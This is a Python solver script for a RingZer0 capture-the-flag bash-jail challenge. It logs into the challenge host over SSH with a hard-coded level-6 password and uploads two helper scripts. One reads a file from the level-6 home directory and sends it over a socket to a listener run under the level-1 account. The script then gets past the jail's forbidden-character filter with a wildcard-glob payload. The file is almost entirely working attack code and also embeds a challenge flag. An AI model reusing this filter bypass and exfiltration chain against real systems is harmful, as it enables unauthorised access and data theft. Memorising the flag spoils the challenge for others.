#!/usr/bin/env python3
import os
import re
import time

import paramiko


HOST = "challenges.ringzer0ctf.com"
FLAG_RE = re.compile(r"FLAG-[A-Za-z0-9_-]+")
LEVEL6_PASS = "FLAG-PcttpB5gR3faGUnuf6i1VP90ZMj42IEn"
PORT = 1111


def read_some(chan, seconds=1.0):
    end = time.time() + seconds
    chunks = []
    while time.time() < end:
        while chan.recv_ready():
            chunks.append(chan.recv(8192).decode("utf-8", "replace"))
            end = time.time() + 0.5
        time.sleep(0.05)
    return "".join(chunks)


def read_until(chan, marker, seconds=10.0):
    end = time.time() + seconds
    chunks = []
    while time.time() < end:
        while chan.recv_ready():
            chunks.append(chan.recv(8192).decode("utf-8", "replace"))
            text = "".join(chunks)
            if marker in text:
                return text
        time.sleep(0.05)
    return "".join(chunks)


def connect(port, user, password):
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(
        HOST,
        port=port,
        username=user,
        password=password,
        look_for_keys=False,
        allow_agent=False,
        timeout=20,
        auth_timeout=20,
        banner_timeout=20,
    )
    return client


def upload(client, path, data):
    sftp = client.open_sftp()
    with sftp.file(path, "w") as f:
        f.write(data)
    sftp.chmod(path, 0o700)
    sftp.close()


def main():
    nonce = os.environ.get("VERIFY_NONCE", "NO_NONCE")
    transcript = [f"NONCE={nonce}\n"]

    sender = f"""#!/usr/bin/env python3
import glob, socket
data=open(glob.glob('/home/level6/*')[0], 'rb').read()
s=socket.create_connection(('127.0.0.1',{PORT}), timeout=5)
s.sendall(data)
s.close()
"""
    listener = f"""#!/usr/bin/env python3
import socket
print('LISTENER_NONCE={nonce}', flush=True)
s=socket.socket()
s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
s.bind(('0.0.0.0',{PORT}))
s.listen(1)
c,a=s.accept()
data=c.recv(4096)
print(data.decode('utf-8','replace'), flush=True)
c.close()
s.close()
"""

    l6_client = connect(10253, "level6", LEVEL6_PASS)
    upload(l6_client, "/tmp/snd", sender)
    transcript.append("UPLOADED_LEVEL6_SENDER=/tmp/snd\n")

    l1_client = connect(10218, "level1", "level1")
    upload(l1_client, "/tmp/lst", listener)
    l1 = l1_client.invoke_shell(term="vt100", width=180, height=60)
    transcript.append("===== LEVEL1 LISTENER =====\n")
    transcript.append(read_until(l1, "Your input:", 5.0))
    l1.sendall("bash\n")
    transcript.append("$ bash\n")
    transcript.append(read_until(l1, "level1@jail-bash", 6.0))
    l1.sendall("python3 /tmp/lst\n")
    transcript.append("$ python3 /tmp/lst\n")
    boot = read_until(l1, f"LISTENER_NONCE={nonce}", 8.0)
    transcript.append(boot)
    if f"LISTENER_NONCE={nonce}" not in boot:
        transcript.append("LISTENER_DID_NOT_BOOT\n")
        print("".join(transcript), end="")
        return 1

    l6 = l6_client.invoke_shell(term="vt100", width=180, height=60)
    transcript.append("\n===== LEVEL6 EXECUTE =====\n")
    transcript.append(read_until(l6, "Your input:", 5.0))
    payload = "/usr/?in/?yt?on3 /tm?/snd"
    forbidden = set("behlpvxADFJOUY26!%'*.;>\\_|")
    bad = sorted(ch for ch in payload if ch in forbidden)
    if bad:
        transcript.append(f"BAD_PAYLOAD_CHARS={bad}\n")
        print("".join(transcript), end="")
        return 2
    l6.sendall(payload + "\n")
    transcript.append(f"$ {payload}\n")
    transcript.append(read_some(l6, 2.0))
    transcript.append(read_some(l1, 5.0))

    l6.close()
    l1.close()
    l6_client.close()
    l1_client.close()

    text = "".join(transcript)
    print(text, end="")
    flags = FLAG_RE.findall(text)
    if not flags:
        print("NO_FLAG")
        print(f"NONCE_ECHO={nonce}")
        return 1
    print(f"LEVEL6_FLAG={flags[-1]}")
    print(f"NONCE_ECHO={nonce}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
